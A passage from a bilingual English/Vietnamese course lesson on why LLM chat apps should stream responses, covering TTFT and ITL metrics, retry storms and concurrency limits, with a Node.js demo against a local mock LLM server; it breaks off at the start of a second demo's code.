      <li><em>Follow-up "why" question:</em> "During load testing you see intermittent <code>Upstream stream ended without a terminal response event</code> errors — do you immediately switch models?" — No: first check whether overlapping load tests or concurrent requests saturated the gateway or VPS before blaming the model itself, and reproduce cleanly in isolation.</li>
      <li><em>Common mistake:</em> Only testing SSE on <code>localhost</code> (missing nginx/CDN buffering) or forgetting to abort upstream LLM calls when a user closes the browser tab.</li>
    </ul>
  </li>
</ol>

<h3>🧪 Practice (15–20 min)</h3>
<div class="callout ok">
  <ol>
    <li>Run Demo 1 (<code>node chay/llm-3-1-vi-sao-streaming/01-tam-ly-cho-va-bao-retry.mjs</code>). Change <code>USER_PATIENCE_MS</code> from <code>300</code> to <code>200</code> and <code>MAX_RETRY_CLICKS</code> from <code>2</code> to <code>3</code>, then re-run. Verify how the buffered mode jumps to <code>4</code> duplicate requests while streaming stays at <code>1</code>.</li>
    <li>Open <code>chay/llm-3-1-vi-sao-streaming/02-do-4-chi-so-ttft-itl-jitter.mjs</code> and add a 4th server profile (<code>port: 18928</code>) simulating a slow, choppy connection (<code>treDauMs: 80, treMs: 55</code>). Run the script and compare its <code>TTFT</code>, <code>ITL avg/p95</code>, and <code>Rate</code> against Profile A — notice how TTFT looks great while ITL and rate reveal sluggish typing.</li>
    <li>In <code>chay/llm-3-1-vi-sao-streaming/03-bo-dinh-tuyen-stream-hay-khong.mjs</code>, add a 4th policy entry <code>extract_booking</code> in <code>DELIVERY_POLICY</code> with <code>mode: 'sync_json'</code> and wire a quick <code>POST /api/labflow/extract-booking</code> route with a booking JSON schema (<code>roomCode</code>, <code>date</code>, <code>seats</code> — already supported by the schema branch in <code>kichBan.json(schema)</code>; update <code>kichBan.json(schema)</code> if you choose custom field names) validated with Zod inside a <code>try/catch</code> around <code>JSON.parse</code>. Confirm <code>llmSrv.nhatKy</code> logs <code>stream: false</code> for it while <code>interactive_chat</code> stays <code>stream: true</code>.</li>
    <li>In <code>chay/llm-3-1-vi-sao-streaming/04-chan-tan-cong-stream-va-bao-ve.mjs</code>, adjust the client disconnect point from <code>receivedChunks === 5</code> to <code>receivedChunks === 20</code> and re-run. Observe how earlier aborts save a much larger share of generated characters while <code>Server huy=true</code> and <code>signalAborted=true</code> still confirm clean cancellation.</li>
  </ol>
  <p><strong>Done when:</strong> all four modified scripts run locally with exit code <code>0</code>, you observe <code>Requests: 4</code> vs <code>1</code> in Demo 1, distinguish smooth vs. choppy ITL in Demo 2, see your new <code>sync_json</code> route logged with <code>stream: false</code> in Demo 3, and confirm <code>Server huy=true</code> in Demo 4.</p>
</div>

<h3>🗂 Key terms</h3>
<div class="kv-grid">
  <div class="kv"><span class="k">Streaming</span><span class="v">Delivering an LLM's generated text incrementally as tokens are produced rather than holding the full answer until completion.</span></div>
  <div class="kv"><span class="k">TTFT (Time-to-First-Token)</span><span class="v">Elapsed time from sending a request until the first visible text chunk reaches the user — the #1 interactive UX metric.</span></div>
  <div class="kv"><span class="k">ITL / TPOT</span><span class="v">Inter-Token Latency / Time Per Output Token — the gap between consecutive streamed chunks that controls visual smoothness and jitter.</span></div>
  <div class="kv"><span class="k">Prefill</span><span class="v">The initial pass where the LLM processes all input tokens (system prompt, history, tools) before it can emit the first output token.</span></div>
  <div class="kv"><span class="k">Fake Stream</span><span class="v">An endpoint using SSE headers that actually buffers chunks (at a gateway or proxy) and bursts them all at the end with near-zero spread.</span></div>
  <div class="kv"><span class="k">Retry Storm</span><span class="v">Impatient users repeatedly clicking Send or Refresh during a silent wait, multiplying duplicate LLM requests and token bills.</span></div>
  <div class="kv"><span class="k">Ghost Billing</span><span class="v">Paying the LLM provider to finish generating tokens after the end user has already closed the tab because the backend failed to abort upstream.</span></div>
  <div class="kv"><span class="k">Delivery Policy Table</span><span class="v">A centralized config mapping each AI task to its model tier, token ceiling, and delivery lane (<code>stream_sse</code>, <code>sync_json</code>, or <code>background_job</code>).</span></div>
</div>

<h3>📌 Summary</h3>
<ul>
  <li>Streaming does not make an LLM finish faster overall, but it turns 8 seconds of dead blank-screen silence into sub-second feedback — preventing frustrated users from double-clicking Send and triggering 3x retry storms.</li>
  <li>Measure all four UX metrics — <strong>TTFT</strong>, <strong>ITL (avg/p95)</strong>, <strong>delivery rate</strong>, and <strong>Total Latency</strong> plus <strong>Spread (%)</strong> — so you can tell smooth streaming apart from heavy prefill pauses and "fake buffered streams."</li>
  <li>Longer prompts and hidden reasoning tokens directly increase TTFT; pair lean prompts with immediate UI status indicators so users never face unexplained silence.</li>
  <li>Do <strong>not</strong> stream everything: keep machine-read JSON pipelines and short classifiers on synchronous non-streaming HTTP, move slow or scheduled tasks into non-streaming background jobs (kept <strong>OFF by default</strong>), and never stream unverified high-stakes policy answers without safeguards.</li>
  <li>Streaming keeps sockets open across Cloudflare, nginx, and your backend: guard VPS capacity with per-user and global concurrency limits (always released in <code>finally</code>), enforce token caps, sanitize incremental UI output, and propagate <code>AbortController</code> on early disconnects to eliminate ghost billing.</li>
  <li>Next in Chapter 3, you will parse raw OpenAI/Anthropic stream events (<a href="/courses/llm-apps/learn?lessonSlug=llm-3-2-stream-api">Lesson 3.2</a>), forward SSE through Express and nginx without buffering (<a href="/courses/llm-apps/learn?lessonSlug=llm-3-3-sse-web">Lesson 3.3</a>), and wire full cancellation (<a href="/courses/llm-apps/learn?lessonSlug=llm-3-4-huy-stream">Lesson 3.4</a>).</li>
</ul>

<a class="link-card" href="https://docs.anthropic.com/en/api/messages" target="_blank" rel="noopener">
  <span class="lc-ico">📜</span>
  <span class="lc-body"><span class="lc-title">Anthropic Messages API — Streaming &amp; Usage Reference</span><span class="lc-sub">Official documentation for Messages API streaming lifecycle, text deltas, stop reasons, and token accounting.</span></span>
</a>
<a class="link-card" href="https://platform.openai.com/docs/api-reference/chat" target="_blank" rel="noopener">
  <span class="lc-ico">📘</span>
  <span class="lc-body"><span class="lc-title">OpenAI Chat Completions API Reference</span><span class="lc-sub">Official reference for stream: true, stream_options.include_usage, max_completion_tokens, and chunk delta fields.</span></span>
</a>
<a class="link-card" href="https://developer.mozilla.org/en-US/docs/Web/API/Server-sent_events" target="_blank" rel="noopener">
  <span class="lc-ico">🌊</span>
  <span class="lc-body"><span class="lc-title">MDN — Using Server-Sent Events (SSE)</span><span class="lc-sub">Clear browser-side guide to text/event-stream framing, headers, and consuming incremental HTTP responses.</span></span>
</a>
<a class="link-card" href="https://html.spec.whatwg.org/multipage/server-sent-events.html" target="_blank" rel="noopener">
  <span class="lc-ico">📐</span>
  <span class="lc-body"><span class="lc-title">WHATWG HTML Standard — Server-Sent Events</span><span class="lc-sub">Authoritative protocol specification for SSE event streams, comment pings, and connection lifecycle.</span></span>
</a>
<a class="link-card" href="https://genai.owasp.org/llm-top-10/" target="_blank" rel="noopener">
  <span class="lc-ico">🛡️</span>
  <span class="lc-body"><span class="lc-title">OWASP Top 10 for LLM Applications</span><span class="lc-sub">Security checklist covering LLM01 Prompt Injection, Improper Output Handling, and Unbounded Consumption relevant to streaming endpoints.</span></span>
</a>
</div>
<div class="ml-vi">
<span class="eyebrow">Chương 3 · Bài 3.1 · Phản hồi dạng streaming</span>
<h2>Vì sao 8 giây màn hình trắng phá hỏng trải nghiệm — và khi nào kiến trúc của bạn thật sự cần streaming</h2>
<p class="lead">Hết Chương 2 (<a href="/courses/llm-apps/learn?lessonSlug=llm-2-4-do-luong-prompt">Bài 2.4</a>), <strong>Trợ lý LabFlow</strong> của bạn đã có một bộ prompt rõ ràng, quản lý phiên bản và có bộ thử hồi quy hẳn hoi. Nhưng ngay cả một prompt đạt 10/10 vẫn tạo cảm giác "app hỏng rồi" nếu sinh viên bấm "Gửi" rồi ngồi nhìn vòng xoay đứng yên suốt 8 giây. Trong bài mở đầu Chương 3 này, bạn sẽ hiểu <strong>vì sao</strong> <strong>streaming (trả dữ liệu từng phần theo dòng)</strong> thay đổi hoàn toàn cảm giác chờ và ngăn cơn bão bấm gửi lại tốn tiền, tự tay đo trọn bộ 4 chỉ số trải nghiệm streaming (<strong>TTFT</strong>, <strong>ITL</strong>, <strong>tốc độ chảy</strong> và <strong>tổng độ trễ</strong>) trên cả hai SDK OpenAI và Anthropic, nắm quy tắc dứt khoát <strong>khi nào KHÔNG nên dùng streaming</strong> (việc chạy nền, luồng JSON cho máy đọc, kiểm duyệt an toàn trước khi hiện), soi góc kẻ xấu nhắm vào kết nối stream, và dựng bộ định tuyến 3 làn kèm chốt giới hạn đồng thời bằng Node.js.</p>

<h3>1. Chờ 8 giây màn hình trắng vs thấy chữ chạy dần: tâm lý trải nghiệm và cơn bão bấm gửi lại</h3>
<p>Với một REST API truyền thống — như lấy hồ sơ sinh viên hay danh sách phòng lab từ PostgreSQL — server xử lý xong trong vài chục mili-giây, người dùng gần như không kịp thấy khoảng chờ. LLM hoạt động khác hẳn: nó sinh câu trả lời <strong>từng token một (mẩu văn bản nhỏ nối tiếp nhau)</strong>. Để viết một đoạn giải thích tiếng Việt dài khoảng 250 từ về quy định đặt phòng và thủ tục mượn bộ kit ESP32, model rất dễ mất từ 6 đến 10 giây từ lúc bắt đầu tới dấu chấm cuối cùng.</p>
<p>Hãy liên tưởng tới lúc bạn gọi cà phê ở quán đông khách. Nếu nhân viên pha chế nhìn bạn ngay, đọc lại món, rồi bạn đứng trước quầy nhìn dòng cà phê đang chảy dần vào ly, chờ 1 phút vẫn thấy thoải mái và yên tâm. Ngược lại, hãy tưởng tượng bạn đưa tiền xong, nhân viên đi thẳng vào sau bức tường kín không nói một lời, bỏ bạn đứng nhìn mặt quầy trống trơn đúng 1 phút đó. Đồng hồ bấm giờ không hề đổi — nhưng đầu óc bạn lập tức nghi ngờ: <em>"Họ quên đơn mình rồi à? Có nên gọi lại không?"</em></p>
<p><strong>Streaming (phản hồi từng phần theo thời gian thực)</strong> chính là cảnh pha cà phê ngay trước mặt khách. Thay vì ôm trọn câu trả lời trên backend cho tới khi model viết xong ký tự cuối cùng, backend đẩy từng mẩu chữ về trình duyệt ngay khoảnh khắc LLM vừa sinh ra — giống như xem tin nhắn hiện dần thay vì chờ nhận cả lá thư giấy niêm phong.</p>

<h4>Nếu làm khung chat AI mà KHÔNG streaming thì sao?</h4>
<ul>
  <li><strong>Cơn bão bấm gửi lại (retry storm — người dùng tự nhân bản hoá đơn API):</strong> Hình dung buổi chấm đồ án nhóm SWP391 với <strong>Trợ lý LabFlow</strong>. Một sinh viên gõ câu hỏi so sánh phòng B201, B204 và quy trình mượn kit ESP32. Backend không stream nên giữ cứng request suốt 8 giây. Mới sang giây thứ 3 mà màn hình vẫn trắng tinh, sinh viên tưởng Wi-Fi trường rớt nên bấm "Gửi" thêm hai lần — hoặc nhấn F5 tải lại trang. Backend lập tức bắn <strong>3 lời gọi LLM giống hệt nhau chạy song song</strong>, đốt gấp 3 lần token và đụng giới hạn tần suất (rate limit) của nhà cung cấp chỉ vì một câu hỏi.</li>
  <li><strong>Cảm giác treo máy và bỏ dùng tính năng:</strong> Người dùng không đo độ trễ bằng mili-giây; họ đo bằng <em>khoảng im lặng không giải thích được</em>. Chỉ cần vài lần thấy ô chat đơ ra, sinh viên mất niềm tin và quay lại nhắn tin trực tiếp cho người quản lý lab.</li>
  <li><strong>Đụng ngưỡng cắt kết nối của hạ tầng (HTTP 524):</strong> Trên hạ tầng thật như <strong>cuongthai.com</strong> (Cloudflare → nginx → Docker trên một VPS 6 GB RAM), Cloudflare tự cắt mọi request HTTP đứng im quá khoảng <strong>100–125 giây</strong> bằng lỗi HTTP <code>524</code>. Nếu một câu hỏi phân tích sâu hoặc model suy luận chậm bị nhốt trong một request HTTP thường mà không stream (hoặc không tách sang việc chạy nền), proxy ở rìa mạng sẽ chặt đứt kết nối ngay trước khi người dùng thấy được một chữ nào.</li>
</ul>

<div class="callout ok"><p>↪ Đã học ở <a href="/courses/api-design/learn?lessonSlug=api-10-3-realtime">API &amp; System Design 10.4 — API thời gian thực: polling, SSE hay WebSocket — chọn hợp đồng</a>: cách <strong>Server-Sent Events (SSE — sự kiện do server đẩy một chiều qua HTTP)</strong> giữ mở một response HTTP duy nhất để đẩy sự kiện từ server về client mà không phải hỏi dò lặp đi lặp lại. Trong bài này, ta đi sâu hẳn vào phần đặc thù của LLM: tâm lý người dùng khi chữ sinh từng token, bộ chỉ số độ trễ streaming, khi nào streaming là lựa chọn sai, và cách bảo vệ kết nối streaming.</p></div>

<p>So sánh dòng thời gian cảm nhận của người dùng trên cùng một tổng thời gian sinh chữ:</p>
<div class="lz-flow">
  <div class="lz-step"><span class="lz-k">Không stream</span><span class="lz-t">0s → 8s màn hình trắng</span><span class="lz-d">Backend chờ model sinh đủ 100% chữ mới trả về. Tới giây thứ 3, người dùng tưởng app treo, bấm Gửi lại và sinh thêm request trùng. Tới giây thứ 8, cả tảng chữ đập ập ra màn hình.</span></div>
  <div class="lz-step"><span class="lz-k">Có streaming</span><span class="lz-t">~0,3s đã thấy chữ đầu</span><span class="lz-d">Vài chữ đầu tiên hiện ra gần như tức thì. Người dùng biết chắc hệ thống đã nhận câu hỏi và bắt đầu đọc câu đầu tiên trong khi model đang viết tiếp câu thứ hai.</span></div>
  <div class="lz-step"><span class="lz-k">Giữa câu trả lời</span><span class="lz-t">Quyền bấm Dừng sớm</span><span class="lz-d">Nếu mới đọc tới câu thứ hai mà người dùng nhận ra mình gõ nhầm mã phòng, họ bấm Dừng ngay (Bài 3.4) thay vì ngồi chịu trận hết 8 giây cho một câu trả lời không cần nữa.</span></div>
  <div class="lz-step"><span class="lz-k">Hoàn tất</span><span class="lz-t">Cùng tổng thời gian, cảm giác nhanh hẳn</span><span class="lz-d">Streaming <em>không</em> làm LLM sinh chữ nhanh hơn — tổng thời gian gần như y nguyên — nhưng người dùng đọc gần xong ngay khi token cuối cùng vừa rơi xuống.</span></div>
</div>

<h4>Demo 1 — Xem tận mắt màn hình trắng kích hoạt bão bấm gửi lại gấp 3 lần so với streaming</h4>
<p><em>Lưu ý chung cho các demo trong bài:</em> mọi lời gọi LLM dưới đây đều chạy cục bộ với <strong>máy chủ LLM giả</strong> (<code>cong-cu/llm-gia.mjs</code>) dùng đúng SDK thật <code>openai</code> (v5.23.2) và <code>@anthropic-ai/sdk</code> (v1.15.0) trên Node 22+. Câu chữ, cách tách token (tiếng Việt có dấu thường tốn nhiều token hơn công thức ước lượng <code>ký tự / 4</code> của máy chủ giả) và độ trễ của model thật sẽ khác, nhưng định dạng request/response/stream và mã đo là thật — trên máy bạn chỉ cần đổi <code>baseURL</code> và nạp khoá thật từ biến môi trường (<code>process.env</code>) là chạy. Mọi số mili-giây dưới đây là kết quả đo từ <em>một lần chạy thật</em> trên máy soạn (macOS arm64, Node v26.8.1) — máy bạn sẽ chênh lệch đôi chút. (Nếu bạn thích viết tệp <code>.ts</code>, Node chạy thẳng TypeScript mặc định từ bản 22.18 / 23.6; bản Node 22 cũ hơn cần thêm cờ <code>--experimental-strip-types</code>.)</p>
<p>Để chạy gọn trong ~2 giây trên máy, Demo 1 thu nhỏ thời gian của một câu trả lời ~10 giây ngoài đời đi 10 lần (<code>treDauMs: 90</code>, <code>treMs: 16</code>, ngưỡng kiên nhẫn của người dùng là <code>300 ms</code> tương ứng ~3 giây màn hình trắng ngoài đời). Lưu ý một chi tiết cài đặt trong <code>callSingleAttempt</code>: trên API thật, chế độ không stream truyền <code>stream: false</code> nhưng vẫn phải chờ GPU sinh xong toàn bộ token mới trả về một cục JSON; ở đây vì máy chủ giả chỉ mô phỏng độ trễ sinh từng token khi <code>stream: true</code> nên nhánh <code>buffered</code> giữ kín hết các chunk ở backend tới lúc xong mới trả ra để tái hiện đúng thời gian chờ màn hình trắng. Hãy nhìn xem cùng 1 câu trả lời và cùng tổng thời gian chạy, số request và số token bị tính tiền chênh nhau thế nào:</p>
<pre><code class="language-javascript">// chay/llm-3-1-vi-sao-streaming/01-tam-ly-cho-va-bao-retry.mjs
// Demo 1: So sánh chờ màn hình trắng (buffered) vs Streaming thật khi người dùng mất kiên nhẫn
// bấm "Gửi" lại mỗi khi quá ngưỡng chờ mà chưa thấy chữ nào.
import OpenAI from 'openai';
import { batLlmGia } from '../../cong-cu/llm-gia.mjs';

const timer = setTimeout(() =&gt; process.exit(1), 15000);
timer.unref();

const LABFLOW_REPLY =
  'Phòng B201 chứa tối đa 30 sinh viên và có 15 bộ kit ESP32 cơ bản, còn B204 chứa tối đa 45 sinh viên kèm máy hiện sóng. Để mượn thiết bị cho đồ án SWP391, trưởng nhóm chọn danh sách linh kiện trên LabFlow và gửi giảng viên duyệt trước 24 giờ.';

// Thu nhỏ thời gian 10x so với câu trả lời ~8–10s ngoài đời để demo chạy xong trong ~2s:
//   treDauMs: 90 ms (mô phỏng ~0.9s TTFT), treMs: 16 ms x ~50 chunk (~800ms decode -&gt; ~8s thật)
const srv = await batLlmGia({
  port: 18921,
  kichBan: {
    treDauMs: 90,
    treMs: 16,
    traLoi: () =&gt; LABFLOW_REPLY,
  },
});

const oa = new OpenAI({
  baseURL: srv.baseURLOpenAI,
  apiKey: 'sk-demo',
  maxRetries: 0,
});

// Ngưỡng kiên nhẫn trong demo (300 ms ở đây ~= 3 giây màn hình trắng ngoài đời)
const USER_PATIENCE_MS = 300;
const MAX_RETRY_CLICKS = 2; // người dùng sốt ruột bấm "Gửi" thêm tối đa 2 lần

async function callSingleAttempt(mode, onFirstVisible) {
  const t0 = performance.now();
  let firstVisibleMs = null;
  let fullText = '';
  let usage = null;

  // Trên API thật, không stream dùng &#96;stream: false&#96; và vẫn phải chờ GPU sinh xong toàn bộ token mới trả 1 cục JSON.
  // Ở đây máy chủ giả chỉ mô phỏng độ trễ từng token khi &#96;stream: true&#96;, nên nhánh 'buffered'
  // giữ kín toàn bộ chunk ở backend tới lúc kết thúc để tái hiện đúng thời gian chờ màn hình trắng.
  const stream = await oa.chat.completions.create({
    model: 'MODEL_TOT',
    stream: true,
    stream_options: { include_usage: true },
    messages: [
      { role: 'system', content: 'Bạn là Trợ lý LabFlow. Trả lời rõ ràng bằng tiếng Việt.' },
      { role: 'user', content: 'So sánh phòng B201 và B204, và cách mượn kit ESP32 cho SWP391?' },
    ],
  });

  for await (const chunk of stream) {
    const delta = chunk.choices[0]?.delta?.content ?? '';
    if (delta) {
      fullText += delta;
      // Ở chế độ stream, người dùng thấy ngay mẩu chữ đầu tiên.
      // Ở chế độ buffered, backend ôm hết tới khi vòng lặp kết thúc mới trả về.
      if (mode === 'stream' &amp;&amp; firstVisibleMs === null) {
        firstVisibleMs = performance.now() - t0;
        onFirstVisible?.();
      }
    }
    if (chunk.usage) usage = chunk.usage;
  }

  const totalMs = performance.now() - t0;
  if (mode === 'buffered' || firstVisibleMs === null) {
    firstVisibleMs = totalMs;
    onFirstVisible?.();
  }

  return {
    firstVisibleMs: Math.round(firstVisibleMs ?? totalMs),
    totalMs: Math.round(totalMs),
    chars: fullText.length,
    promptTokens: usage?.prompt_tokens ?? 0,
    completionTokens: usage?.completion_tokens ?? 0,
  };
}

async function simulateUserSession(mode) {
  const startCount = srv.nhatKy.length;
  const activeCalls = [];
  let userSawFirstText = false;
  let extraClicks = 0;

  // Lượt gửi đầu tiên — bật userSawFirstText ngay khoảnh khắc chữ đầu tiên hiện lên màn hình
  const firstPromise = callSingleAttempt(mode, () =&gt; {
    userSawFirstText = true;
  });
  activeCalls.push(firstPromise);

  // Dùng chung một vòng lặp kiểm tra cho CẢ hai chế độ: cứ qua USER_PATIENCE_MS mà màn hình còn trắng thì bấm Gửi lại
  for (let i = 0; i &lt; MAX_RETRY_CLICKS; i++) {
    await new Promise((r) =&gt; setTimeout(r, USER_PATIENCE_MS));
    if (!userSawFirstText) {
      extraClicks++;
      activeCalls.push(callSingleAttempt(mode));
    }
  }

  const results = await Promise.all(activeCalls);
  const requestsSent = srv.nhatKy.length - startCount;
  const billedIn = results.reduce((sum, r) =&gt; sum + r.promptTokens, 0);
  const billedOut = results.reduce((sum, r) =&gt; sum + r.completionTokens, 0);

  return {
    mode,
    firstVisibleMs: results[0].firstVisibleMs,
    totalMs: results[0].totalMs,
    extraClicks,
    requestsSent,
    billedIn,
    billedOut,
    totalTokens: billedIn + billedOut,
  };
}

try {
  const buffered = await simulateUserSession('buffered');
  const streamed = await simulateUserSession('stream');

  console.log('=== MO PHONG TAM LY NGUOI DUNG (NGUONG KIEN NHAN = 300ms TRONG DEMO) ===');
  for (const r of [buffered, streamed]) {
    console.log(
      &#96;&#36;{r.mode.padEnd(9)} | FirstText: &#36;{String(r.firstVisibleMs).padStart(4)} ms | Total: &#36;{String(r.totalMs).padStart(4)} ms | BamGuiLai: &#36;{r.extraClicks} | Requests: &#36;{r.requestsSent} | TotalTokens(est): &#36;{r.totalTokens}&#96;
    );
  }
  const ratio = (buffered.totalTokens / streamed.totalTokens).toFixed(1);
  console.log(
    &#96;&#92;nKet luan: Cung 1 cau tra loi (&#36;{LABFLOW_REPLY.length} ky tu), khong stream khien nguoi dung cho &#36;{buffered.firstVisibleMs} ms man hinh trang, bam gui lai &#36;{buffered.extraClicks} lan -&gt; ton gap &#36;{ratio}x token so voi streaming (&#36;{streamed.firstVisibleMs} ms da thay chu dau tien).&#96;
  );
} finally {
  await srv.dong();
}</code></pre>
<div class="out">=== MO PHONG TAM LY NGUOI DUNG (NGUONG KIEN NHAN = 300ms TRONG DEMO) ===
buffered  | FirstText: 1022 ms | Total: 1022 ms | BamGuiLai: 2 | Requests: 3 | TotalTokens(est): 315
stream    | FirstText:  103 ms | Total: 1055 ms | BamGuiLai: 0 | Requests: 1 | TotalTokens(est): 105

Ket luan: Cung 1 cau tra loi (241 ky tu), khong stream khien nguoi dung cho 1022 ms man hinh trang, bam gui lai 2 lan -&gt; ton gap 3.0x token so voi streaming (103 ms da thay chu dau tien).</div>

<p>Đọc kỹ hai dòng kết quả đó. Tổng thời gian hoàn tất gần như y hệt nhau (<code>1022 ms</code> so với <code>1055 ms</code>) — streaming không hề làm GPU chạy nhanh hơn. Nhưng vì bản giữ đệm (<code>buffered</code>) để người dùng nhìn màn hình trắng quá mốc <code>300 ms</code>, người dùng sốt ruột bấm gửi lại <code>2</code> lần, biến <code>1</code> request (<code>105</code> token ước lượng) thành <code>3</code> request (<code>315</code> token — <strong>đắt gấp 3,0 lần</strong>). Trong khi đó, bản streaming hiện chữ đầu tiên ngay ở <code>103 ms</code>, giữ người dùng yên tâm đọc tiếp với đúng 1 lời gọi sạch sẽ.</p>

<h3>2. Time-to-First-Token (TTFT) và bộ bốn chỉ số người dùng thật sự cảm nhận</h3>
<p>Ở <a href="/courses/llm-apps/learn?lessonSlug=llm-0-2-chon-model">Bài 0.2</a>, bạn đã làm quen với <strong>Time-to-First-Token (TTFT — thời gian tới mẩu chữ đầu tiên)</strong> khi chọn nhóm model. Tuy nhiên, khi thiết kế tính năng streaming thật, chỉ nhìn mỗi TTFT là chưa đủ — bạn cần theo dõi trọn <strong>bộ 4 chỉ số</strong> vì TTFT nhanh vẫn có thể đi kèm cảnh chữ giật cục hoặc proxy giữ đệm:</p>
<ol>
  <li><strong>TTFT — Time-to-First-Token (thời gian tới token hiển thị đầu tiên):</strong> tính từ lúc gửi request tới lúc <em>mẩu chữ đầu tiên</em> hiện lên mắt người dùng. Đây là chỉ số trải nghiệm (UX) quan trọng nhất với ứng dụng tương tác vì nó trả lời ngay câu hỏi "app có đang sống không?".</li>
  <li><strong>ITL / TPOT — Inter-Token Latency / Time Per Output Token (độ trễ giữa hai token / thời gian sinh mỗi token đầu ra):</strong> khoảng thời gian chờ giữa hai mẩu chữ liên tiếp sau khi chữ đầu đã hiện. Mắt người đọc rất êm khi chữ chảy đều nhịp; nhưng nếu ITL nhảy thất thường (<code>p95</code> hoặc <code>max</code> cao — gọi là <strong>jitter / độ giật</strong>), chữ đứng im 1,5 giây rồi nhảy phốc hai dòng, cảm giác rất khó chịu dù TTFT ban đầu đẹp.</li>
  <li><strong>Delivery Rate / Throughput (tốc độ chảy chữ — số chunk hoặc token mỗi giây):</strong> tốc độ chữ chạy ra trong pha sinh (decode). Quá chậm thì người đọc phải ngồi chờ từng chữ; còn nếu tốc độ vọt lên mức phi lý (hàng trăm chunk mỗi giây), đó lại là dấu hiệu lộ tẩy của một <strong>stream giả bị giữ đệm</strong> dồn cục ở cuối!</li>
  <li><strong>Total Latency (tổng độ trễ đầu-cuối):</strong> tổng thời gian từ lúc gửi request tới sự kiện kết thúc. Chỉ số này ít áp lực hơn với khung chat có người đang đọc theo, nhưng là chỉ số sống còn với luồng máy đọc JSON (code phải đợi đủ ngoặc đóng <code>}</code> mới parse được).</li>
</ol>

<h4>Vì sao TTFT bỗng nhiên tăng vọt?</h4>
<p>Trước khi nhả ra được dù chỉ 1 token đầu ra, LLM bắt buộc phải chạy qua pha <strong>prefill (nạp và đọc toàn bộ đầu vào)</strong>: xử lý hết từng token bạn gửi lên (system prompt + lịch sử hội thoại + ví dụ few-shot + định nghĩa tool). Một prompt phình to 6.000 token sẽ tốn thời gian prefill lâu hơn hẳn một prompt gọn 300 token. Thêm vào đó, với các <strong>reasoning model (model suy luận)</strong>, model còn mất thêm vài giây sinh các token suy nghĩ ẩn (<code>reasoning_tokens</code> / <code>thinking_tokens</code>) trước khi phát ra mẩu chữ hiển thị đầu tiên — khiến màn hình trông như đang im lặng lâu hơn. Cuối cùng, độ trễ mạng, hàng đợi phía nhà cung cấp và bộ đệm ở reverse proxy đều cộng thẳng vào TTFT.</p>

<div class="callout ok"><p>↪ Đã học ở <a href="/courses/api-design/learn?lessonSlug=api-8-1-so-lieu">API &amp; System Design 8.1 — Ngân sách độ trễ</a> và <a href="/courses/nginx/learn?lessonSlug=nginx-3-4-timeout">Nginx 3.4 — Timeout: mỗi cái đo cái gì, và cú 200 nói dối</a>: thời gian của một request HTTP thường đi đâu qua vòng mạng, bắt tay TLS và các ngưỡng timeout của Nginx. Dưới đây ta bóc riêng từng tầng trong đường đi của một luồng LLM — từ trình duyệt tới GPU — để thấy chính xác tầng nào có thể làm hỏng TTFT hoặc giữ đệm ngầm.</p></div>

<div class="lz-stack">
  <div class="lz-layer"><span class="lz-k">1. Giao diện trình duyệt</span><span class="lz-v">Gửi <code>POST /api/chat</code>, hiện ngay trạng thái phản hồi tức thì ("Đang kết nối...") và vẽ dần từng mẩu chữ an toàn mà không làm giật bố cục.</span></div>
  <div class="lz-layer"><span class="lz-k">2. Rìa Cloudflare</span><span class="lz-v">DNS + proxy CDN. Cắt các request HTTP im lặng quá khoảng ~100–125 giây (lỗi HTTP <code>524</code>); streaming giữ dòng byte chảy liên tục để câu trả lời dài không bị cắt ngang.</span></div>
  <div class="lz-layer"><span class="lz-k">3. Nginx Reverse Proxy</span><span class="lz-v">Mặc định <code>proxy_buffering on</code> hoặc nén gzip có thể âm thầm gom các mẩu SSE nhỏ trong RAM cho tới khi đầy bộ đệm — biến stream thật thành stream giả nếu không tắt đúng cách (Bài 3.3).</span></div>
  <div class="lz-layer"><span class="lz-k">4. Backend Node / FastAPI</span><span class="lz-v">Xác thực người dùng, kiểm tra giới hạn tần suất và số stream đồng thời, chuyển tiếp chunk LLM ngay lập tức không gom toàn bộ, và ngắt upstream khi khách rời đi.</span></div>
  <div class="lz-layer"><span class="lz-k">5. Nhà cung cấp LLM (GPU)</span><span class="lz-v">Chờ hàng đợi → <strong>Prefill</strong> (đọc toàn bộ prompt vào) → pha <strong>Reasoning</strong> ẩn (nếu có) → <strong>Token #1 (TTFT)</strong> → pha <strong>Decode</strong> từng token (ITL / tốc độ chảy) → sự kiện kết thúc + <code>usage</code>.</span></div>
</div>

<div class="note-ct"><strong>Kinh nghiệm vận hành thật trên cuongthai.com:</strong>
  <ul>
    <li><strong>"Stream giả" có thật ngoài đời:</strong> Khi đo các cổng LLM nối với cuongthai.com, có một cổng trả về cả trăm mẩu SSE trong <em>cùng một mili-giây</em>. Về mặt header HTTP vẫn là <code>text/event-stream</code>, nhưng mắt người dùng vẫn nhìn màn hình trắng rồi chữ văng ra một cục.</li>
    <li><strong>Kiểm cái gì đang chạy chồng trước khi đổ lỗi cho model:</strong> Lỗi <code>Upstream stream ended without a terminal response event</code> trên cuongthai.com từng suýt bị ghi vào tài liệu là "model này hỏng khi stream". Đo lại lúc hệ thống vắng thì chạy trơn tru — nguyên nhân thật là có một phép đo khác chạy chồng cùng lúc làm quá tải cổng.</li>
  </ul>
</div>

<h4>Demo 2 — Đo TTFT, ITL (trung bình/p95), tốc độ chảy, tổng thời gian và độ trải trên cả OpenAI và Anthropic SDK</h4>
<p>Chạy <code>chay/llm-3-1-vi-sao-streaming/02-do-4-chi-so-ttft-itl-jitter.mjs</code> để so sánh 3 tình huống thực tế trên cả hai SDK chính thức: (A) prompt gọn + stream mượt, (B) prompt dài/suy luận ẩn làm TTFT cao nhưng decode vẫn mượt, và (C) cổng "stream giả" giữ đệm rồi xả một lần:</p>
<pre><code class="language-javascript">// chay/llm-3-1-vi-sao-streaming/02-do-4-chi-so-ttft-itl-jitter.mjs
// Demo 2: Đo đủ 4 chỉ số UX streaming (TTFT, ITL avg/p95/max, tốc độ chảy, Total)
// trên cả OpenAI SDK và Anthropic SDK để phân biệt stream mượt, prefill nặng và stream giả.
import OpenAI from 'openai';
import Anthropic from '@anthropic-ai/sdk';
import { batLlmGia } from '../../cong-cu/llm-gia.mjs';

const timer = setTimeout(() =&gt; process.exit(1), 15000);
timer.unref();

const ANSWER =
  'Quy trình đặt phòng lab trên LabFlow gồm 4 bước: chọn phòng phù hợp sức chứa, chọn khung giờ trong khoảng 07:30 đến 21:00, nhập mã lớp học phần cùng danh sách thiết bị cần mượn, và theo dõi trạng thái duyệt từ giảng viên.';

// 3 hồ sơ độ trễ hay gặp ngoài thực tế
const srvSmooth = await batLlmGia({
  port: 18922,
